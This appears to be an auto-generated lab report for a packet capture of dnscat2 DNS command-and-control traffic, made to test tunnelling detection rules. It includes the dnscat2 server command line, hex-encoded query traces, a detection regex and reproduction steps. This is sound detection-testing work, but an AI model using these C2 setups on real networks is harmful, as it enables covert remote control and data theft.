# domain.pcap

<!-- Written by cyberlab 1.8.0 on 2026-12-05T20:57:15Z; regenerate with: cyberlab doc <lab> domain.pcap -->

Domain mode: <hex>.tunnel.example queries; rule 343: 10 all-hex queries of 24+ chars to one domain in 60 s; fires.

| | |
|---|---|
| Mission | command-and-control over DNS with dnscat2 in its two addressing modes, plus ordinary lookups as benign |
| Standards | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) |
| Lab | `mmt-g2-342-dnscat2` |
| Origin | **lab capture** |
| Created | 2026-12-05T20:57:15Z |
| Frames | 40 (ether, pcap) |
| Duration | 19.054721 seconds (first packet 2026-12-05 20:56:50.545683 UTC) |
| Size | 9584 bytes |
| SHA-256 | `a6559bd1527e905ff09825515869595aa5e3d438faf66a0ab7accc4f5f2452bc` |
| Verification | PASS against `expect.json` |
| cyberlab | 1.8.0 |

## Who is who

**Attacker `172.27.0.2`** (lab service `generator`, built from `generator-image/`) attacks **Victim `172.27.0.1`** (lab service `victim`, built from `victim-image/`). The capture ran in the victim's network namespace: the trace shows the traffic as the victim saw it.

```mermaid
flowchart LR
  subgraph net["lab network: internal, no route out"]
    n0["Attacker<br/>172.27.0.2<br/>service generator<br/>built from generator-image/"]
    n1["Victim<br/>172.27.0.1<br/>service victim<br/>built from victim-image/"]
  end
  n0 -- "20 frames" --> n1
  n1 -- "20 frames" --> n0
  n1 -.- cap(["capture: tcpdump in the network namespace of service victim"])
  classDef attacker stroke:#d33,stroke-width:3px
  classDef victim stroke:#36c,stroke-width:3px
  class n0 attacker
  class n1 victim
```

| Role | Address | MAC | Lab service (image) | Frames sent | Frames received | Known from |
|---|---|---|---|---|---|---|
| Attacker | `172.27.0.2` | `42:52:20:ec:6f:e6` | `generator` (built from `generator-image/`) | 20 | 20 | Docker, while the lab ran |
| Victim | `172.27.0.1` | `e6:32:1a:7f:ec:d9` | `victim` (built from `victim-image/`) | 20 | 20 | Docker, while the lab ran |

_The lab's `generator` service is the attacker and its `victim` service the victim: the generator is called the attacker only in attack traces (name starting with `attack`, or a `Traces:` line saying the rule fires). Docker assigns the addresses on each run._

## Standards

The public catalogue entries for what this mission reproduces (the brief's `Standards:` line), with the method the lab follows below them:

| Catalogue | ID | Name, and where the mapping comes from |
|---|---|---|
| ATT&CK technique | [T1071.004](https://attack.mitre.org/techniques/T1071/004/) | Application Layer Protocol: DNS (attack.mitre.org, fetched 2026-12-05) |

The entries describe the attack of the whole mission. A benign or control trace does not show it: its description and *Mechanism* say what it shows instead.

**Method followed:** dnscat2 doc/protocol.md (hex encoding, tag prefix or domain postfix, TXT/CNAME/MX/A/AAAA) → the real client talks straight to the real server

## What it contains

- **Protocol:** DNS over UDP 53
- **Made for:** mmt-rule-generator (issue #91 batch 2, writer mmt-G2): test_rule.sh --attack/--benign for rules 342 (dnscat. tag) and 343 (hex-label tunnel queries)
- **Mission scope:** DNS tunnelling with dnscat2 (client and server), for mmt-security rules
- **Requested:** 2026-12-05: issue #91 batch 2 → tag.pcap, domain.pcap, benign.pcap

### Exchange

30 of 40 frames, in order, from `tshark -n`: dashed arrows are sent by the victim, solid ones by everyone else.

```mermaid
sequenceDiagram
  participant p0 as Attacker<br/>172.27.0.2
  participant p1 as Victim<br/>172.27.0.1
  p0->>p1: [1] 0.000 s DNS Standard query 0xf402 CNAME c9080342db0000000042c17ae…
  p1-->>p0: [2] 0.067 s DNS Standard query response 0xf402 No such name CNAME c90…
  p0->>p1: [3] 1.019 s DNS Standard query 0xfba2 CNAME 26410342db0000000042c17ae…
  p1-->>p0: [4] 1.019 s DNS Standard query response 0xfba2 No such name CNAME 264…
  p0->>p1: [5] 2.021 s DNS Standard query 0x9ea7 MX 93fd0342db0000000042c17ae423…
  p1-->>p0: [6] 2.021 s DNS Standard query response 0x9ea7 No such name MX 93fd03…
  p0->>p1: [7] 3.023 s DNS Standard query 0x72c5 TXT 35ab0342db0000000042c17ae42…
  p1-->>p0: [8] 3.023 s DNS Standard query response 0x72c5 No such name TXT 35ab0…
  p0->>p1: [9] 4.025 s DNS Standard query 0x1b41 MX f7f10342db0000000042c17ae423…
  p1-->>p0: [10] 4.025 s DNS Standard query response 0x1b41 No such name MX f7f10…
  p0->>p1: [11] 5.027 s DNS Standard query 0x5c96 MX 640c0342db0000000042c17ae42…
  p1-->>p0: [12] 5.027 s DNS Standard query response 0x5c96 No such name MX 640c0…
  p0->>p1: [13] 6.029 s DNS Standard query 0x1663 CNAME 34ea0342db0000000042c17a…
  p1-->>p0: [14] 6.029 s DNS Standard query response 0x1663 No such name CNAME 34…
  p0->>p1: [15] 7.031 s DNS Standard query 0x7e48 CNAME 4c100342db0000000042c17a…
  p1-->>p0: [16] 7.032 s DNS Standard query response 0x7e48 No such name CNAME 4c…
  p0->>p1: [17] 8.033 s DNS Standard query 0x261a MX 0f1b0342db0000000042c17ae42…
  p1-->>p0: [18] 8.034 s DNS Standard query response 0x261a No such name MX 0f1b0…
  p0->>p1: [19] 9.035 s DNS Standard query 0x5413 MX 907c0342db0000000042c17ae42…
  p1-->>p0: [20] 9.036 s DNS Standard query response 0x5413 No such name MX 907c0…
  p0->>p1: [21] 10.037 s DNS Standard query 0xc2ad TXT abea0342db0000000042c17ae…
  p1-->>p0: [22] 10.038 s DNS Standard query response 0xc2ad No such name TXT abe…
  p0->>p1: [23] 11.039 s DNS Standard query 0x7e40 TXT 2cc00342db0000000042c17ae…
  p1-->>p0: [24] 11.040 s DNS Standard query response 0x7e40 No such name TXT 2cc…
  p0->>p1: [25] 12.041 s DNS Standard query 0x9877 TXT 81930342db0000000042c17ae…
  p1-->>p0: [26] 12.042 s DNS Standard query response 0x9877 No such name TXT 819…
  p0->>p1: [27] 13.043 s DNS Standard query 0x5771 MX 16190342db0000000042c17ae4…
  p1-->>p0: [28] 13.044 s DNS Standard query response 0x5771 No such name MX 1619…
  p0->>p1: [29] 14.045 s DNS Standard query 0xd59f CNAME a0350342db0000000042c17…
  p1-->>p0: [30] 14.045 s DNS Standard query response 0xd59f No such name CNAME a…
  Note over p0,p1: 10 more frame(s) not drawn
```

### Traffic over time

```mermaid
%%{init: {"themeVariables": {"xyChart": {"plotColorPalette": "#3b6fd1"}}}}%%
xychart-beta
  title "Frames per 1 s, all directions"
  x-axis "seconds since the first frame" ["0", "1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "11", "12", "13", "14", "15", "16", "17", "18", "19"]
  y-axis "frames"
  bar [2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2, 2]
```

### Protocols

```mermaid
pie showData
  title Frames by protocol (the top layer of each frame)
  "DNS" : 40
```

<details>
<summary>tshark output: protocol hierarchy, conversations, first 40 packets</summary>

Protocol hierarchy (`tshark -qz io,phs`):

```text
eth                                      frames:40 bytes:8920
  ip                                     frames:40 bytes:8920
    udp                                  frames:40 bytes:8920
      dns                                frames:40 bytes:8920
```

IPv4 conversations (1, `tshark -qz conv,ip`):

```text
                                               |       <-      | |       ->      | |     Total     |    Relative    |   Duration   |
                                               | Frames  Bytes | | Frames  Bytes | | Frames  Bytes |      Start     |              |
172.27.0.2           <-> 172.27.0.1                20 4460 bytes      20 4460 bytes      40 8920 bytes     0.000000000        19.0547
```

Packets (`tshark -n -r domain.pcap`):

```text
    1   0.000000   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xf402 CNAME c9080342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
    2   0.067054   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xf402 No such name CNAME c9080342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
    3   1.018581   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xfba2 CNAME 26410342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
    4   1.018994   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xfba2 No such name CNAME 26410342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
    5   2.020800   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x9ea7 MX 93fd0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
    6   2.021252   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x9ea7 No such name MX 93fd0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
    7   3.023016   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x72c5 TXT 35ab0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415 …
    8   3.023369   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x72c5 No such name TXT 35ab0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd6 …
    9   4.024934   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x1b41 MX f7f10342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   10   4.025333   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x1b41 No such name MX f7f10342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   11   5.026872   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x5c96 MX 640c0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   12   5.027273   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x5c96 No such name MX 640c0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   13   6.029086   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x1663 CNAME 34ea0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
   14   6.029471   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x1663 No such name CNAME 34ea0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
   15   7.031200   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x7e48 CNAME 4c100342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
   16   7.031617   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x7e48 No such name CNAME 4c100342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
   17   8.033189   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x261a MX 0f1b0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   18   8.033721   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x261a No such name MX 0f1b0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   19   9.035178   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x5413 MX 907c0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   20   9.035651   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x5413 No such name MX 907c0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   21  10.037160   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xc2ad TXT abea0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415 …
   22  10.037523   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xc2ad No such name TXT abea0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd6 …
   23  11.039094   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x7e40 TXT 2cc00342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415 …
   24  11.039602   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x7e40 No such name TXT 2cc00342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd6 …
   25  12.041129   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x9877 TXT 81930342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415 …
   26  12.041579   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x9877 No such name TXT 81930342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd6 …
   27  13.043213   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x5771 MX 16190342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   28  13.043561   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x5771 No such name MX 16190342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   29  14.044978   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xd59f CNAME a0350342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
   30  14.045350   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xd59f No such name CNAME a0350342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
   31  15.046786   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x2e95 MX 1de50342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   32  15.047267   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x2e95 No such name MX 1de50342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   33  16.048877   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xfe12 MX a4250342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   34  16.049270   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xfe12 No such name MX a4250342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
   35  17.050799   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xf2d2 TXT dea40342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415 …
   36  17.051180   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xf2d2 No such name TXT dea40342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd6 …
   37  18.052573   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0xc58f CNAME d6440342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b4 …
   38  18.052940   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0xc58f No such name CNAME d6440342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8d …
   39  19.054324   172.27.0.2 → 172.27.0.1   DNS 223 Standard query 0x52ec MX 799f0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64b9c3941d048779d46b415. …
   40  19.054721   172.27.0.1 → 172.27.0.2   DNS 223 Standard query response 0x52ec No such name MX 799f0342db0000000042c17ae423b324d0c0c904043f7fc3dec9227f4d3a.05ca379f2f65cab6085e4d6ffd969dc50d8dd64 …
```

</details>

## Mechanism: DNS command and control with dnscat2 (T1071.004)

**Who is who:** the implant is the lab's `generator` service (dnscat2 C client); the C2 server is the `victim` service (dnscat2 Ruby server on UDP 53). Docker gives them new addresses on every run: each trace's document opens with them.

```mermaid
sequenceDiagram
  participant C as Implant (dnscat2 client)
  participant S as C2 server (dnscat2 server)
  loop poll about every second
    C->>S: TXT/CNAME/MX? dnscat.<hex> or <hex>.tunnel.example
    S-->>C: answer carrying hex-encoded data
  end
```

dnscat2 carries its own reliable session protocol inside DNS names: every message is hex-encoded and either prefixed with the tag "dnscat." (sent straight to the server) or followed by the attacker's domain (reaching the server through the resolver hierarchy). The client polls continuously, so a host sends many queries with long all-hex labels to one domain. A detector keys on the dnscat tag, or on repeated long hex labels under one base domain.

### In this trace

```mermaid
sequenceDiagram
  participant C as generator (dnscat --dns domain=tunnel.example)
  participant S as victim (dnscat2.rb)
  C->>S: <hex>.tunnel.example queries for 20 s
```

### References

- [T1071.004 Application Layer Protocol: DNS](https://attack.mitre.org/techniques/T1071/004/)
- [dnscat2 doc/protocol.md](https://github.com/iagox86/dnscat2/blob/master/doc/protocol.md)

## What was checked

Expectations in `expect.json` (written from the mission before the trace was generated):

```json
[
  {"filter": "dns.flags.response == 0 && dns.qry.name matches \"^[0-9a-fA-F.]{24,}\\\\.tunnel\\\\.example$\"", "min": 10, "claim": "domain mode: <hex>.tunnel.example queries"},
  {"filter": "dns", "min": 1, "endpoints": 2}
]
```

Result of the last `cyberlab verify` (`out/verify.json`): **PASS**

- PASS link type ether (Ethernet, Linux cooked or raw IP)
- PASS 40 frames (1..10000)
- PASS 'dns.flags.response == 0 && dns.qry.name matches "^[0-9a-fA-F.]{24,}\\.tunnel\\.example$"' matches 20 frame(s), expected 10..∞ [claim: domain mode: <hex>.tunnel.example queries]
- PASS 'dns' matches 40 frame(s), expected 1..∞; 2 distinct source(s), expected >= 2

Lab checks at generation: isolation policy, running-lab isolation and teardown passed; the generator exited 0; tcpdump dropped 0 packet(s).

## How it was generated

```mermaid
flowchart LR
  s0["cyberlab run, mode domain"]
  s1["isolation policy checked#59; lab up on an internal network"]
  s2["generator sends the traffic#59; tcpdump captures it in the victim's namespace"]
  s3[("out/domain.pcap, 0 packets dropped")]
  s4["teardown checked: nothing left"]
  s5["verify against expect.json: 4 checks, PASS"]
  s6["out/domain.md"]
  s0 --> s1 --> s2 --> s3 --> s4 --> s5 --> s6
```

- **Generator:** lab — the real dnscat2 client and server
- **Server/client:** dnscat2 42f8d78 (server on ruby:3.3, client built on debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e); dig (Debian 12)
- **Command:** `cyberlab run <lab> domain`
- **Environment:** `MODE=domain`, `PCAP=domain`, `CYBERLAB_TIMEOUT=600`

Lab services (resolved `docker-compose.yml` for this mode; one internal network, no published ports):

| Service | Image or build | Runs |
|---|---|---|
| capture | `cyberlab/tools:local` | `tcpdump -Z root -i eth0 -B 32768 --immediate-mode -U -w /cap/domain.pcap udp port 53` (network of `service:victim`) |
| generator | built from `generator-image/Dockerfile` | `sh /lab/gen.sh victim domain` |
| victim | built from `victim-image/Dockerfile` | `ruby /opt/dnscat2/server/dnscat2.rb --dns host=0.0.0.0,port=53,domain=tunnel.example --secret=labsecret0 --no-cache` |

Source-build inputs recorded from the built images' Dockerfiles:

| Service | Dockerfile | ADD URL | --checksum | image.revision | image.source |
|---|---|---|---|---|---|
| generator | `generator-image/Dockerfile` | https://github.com/iagox86/dnscat2/archive/42f8d783488836c0e24ff25571684170be0a0cc2.tar.gz | `sha256:6cd434471312a00999014fb5f1f52465b1414669baef2436896189798617f91d` | 42f8d783488836c0e24ff25571684170be0a0cc2 | https://github.com/iagox86/dnscat2 |
| victim | `victim-image/Dockerfile` | https://github.com/iagox86/dnscat2/archive/42f8d783488836c0e24ff25571684170be0a0cc2.tar.gz | `sha256:6cd434471312a00999014fb5f1f52465b1414669baef2436896189798617f91d` | 42f8d783488836c0e24ff25571684170be0a0cc2 | https://github.com/iagox86/dnscat2 |

Images at generation:

| Image | Image ID | Registry digest | Platform |
|---|---|---|---|
| `cyberlab/tools:local` | `sha256:38d34b50f18b` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-342-dnscat2-victim:latest` | `sha256:4072a07050ce` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| `cyberlab-mmt-g2-342-dnscat2-generator:latest` | `sha256:d2b491394212` | built locally (rebuild it from its Dockerfile) | linux/arm64 |
| base `debian:12-slim@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | `sha256:c59f6dfd2656` | `debian@sha256:e67eeead736ff7bbe258ef088bff683635c561b1fcfefad0806c1df4ab49ce0e` | linux/arm64/v8 |
| base `ruby:3.3@sha256:21e6a5125535e13999143c49b6471f68c92a74d8faad0a3541c51b11de0266ad` | `sha256:a2d56d07bd5c` | `ruby@sha256:21e6a5125535e13999143c49b6471f68c92a74d8faad0a3541c51b11de0266ad` | linux/arm64/v8 |

- **Tools image:** `cyberlab/tools:local` `sha256:38d34b50f18b` (TShark (Wireshark) 4.2.5 (Git commit 798e06a0f7be); tcpdump version 4.99.4; Python 3.12.13)
- **Host:** Docker 29.2.1 on linux/aarch64

Lab input files (recorded at generation; paths relative to the lab directory):

| File | SHA-256 | Now |
|---|---|---|
| [`docker-compose.yml`](../docker-compose.yml) | `0f9bfda11c60a52d…` | same |
| [`gen.sh`](../gen.sh) | `5a185790328b551e…` | same |
| [`generator-image/Dockerfile`](../generator-image/Dockerfile) | `bafe3c359494236b…` | same |
| [`victim-image/Dockerfile`](../victim-image/Dockerfile) | `16f9e212abba642c…` | same |

Generator output (last 15 lines of [`domain.generator.log`](domain.generator.log)):

```text
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
[[ ERROR ]] :: DNS: RCODE_NAME_ERROR
```

## How to reproduce

1. Install Docker with Compose v2 and the cyberlab skill (version 1.8.0) from https://github.com/montimage-projects/cyberlab, then build its tools image: `cyberlab build`.
2. Copy this lab directory (`mmt-g2-342-dnscat2`) with the input files listed above; check their sha256. `mission.md` and `expect.json` come with it.
3. Run `cyberlab run <lab-dir> domain` with the copy as `<lab-dir>`. It regenerates `out/domain.pcap` and verifies it against `expect.json`; it ends with `RESULT PASS` when the new trace shows what this one shows.

**What "the same" means for a lab capture.** A rerun gives an equivalent trace, not the same file: timestamps, TCP initial sequence numbers, client ports, the addresses Docker assigns (addresses pinned in `docker-compose.yml` stay the same) and the server's own timing change on every run, so the sha256 will differ. The rerun is equivalent when the expectations above pass and the packet list shows the same exchange (same messages, same order, same counts).

To get closer to the original:

- Use the same image versions. Pull by the registry digests in *Images at generation* (`image: name@sha256:…`) instead of a tag that may have moved.
- Built images (`build:`) are rebuilt from their Dockerfiles. Packages installed without a version (apk, apt, pip) can resolve to newer releases: pin them, or reuse the base image digests above.
- Run on the same CPU architecture: arm64 and amd64 hosts pull different image variants.
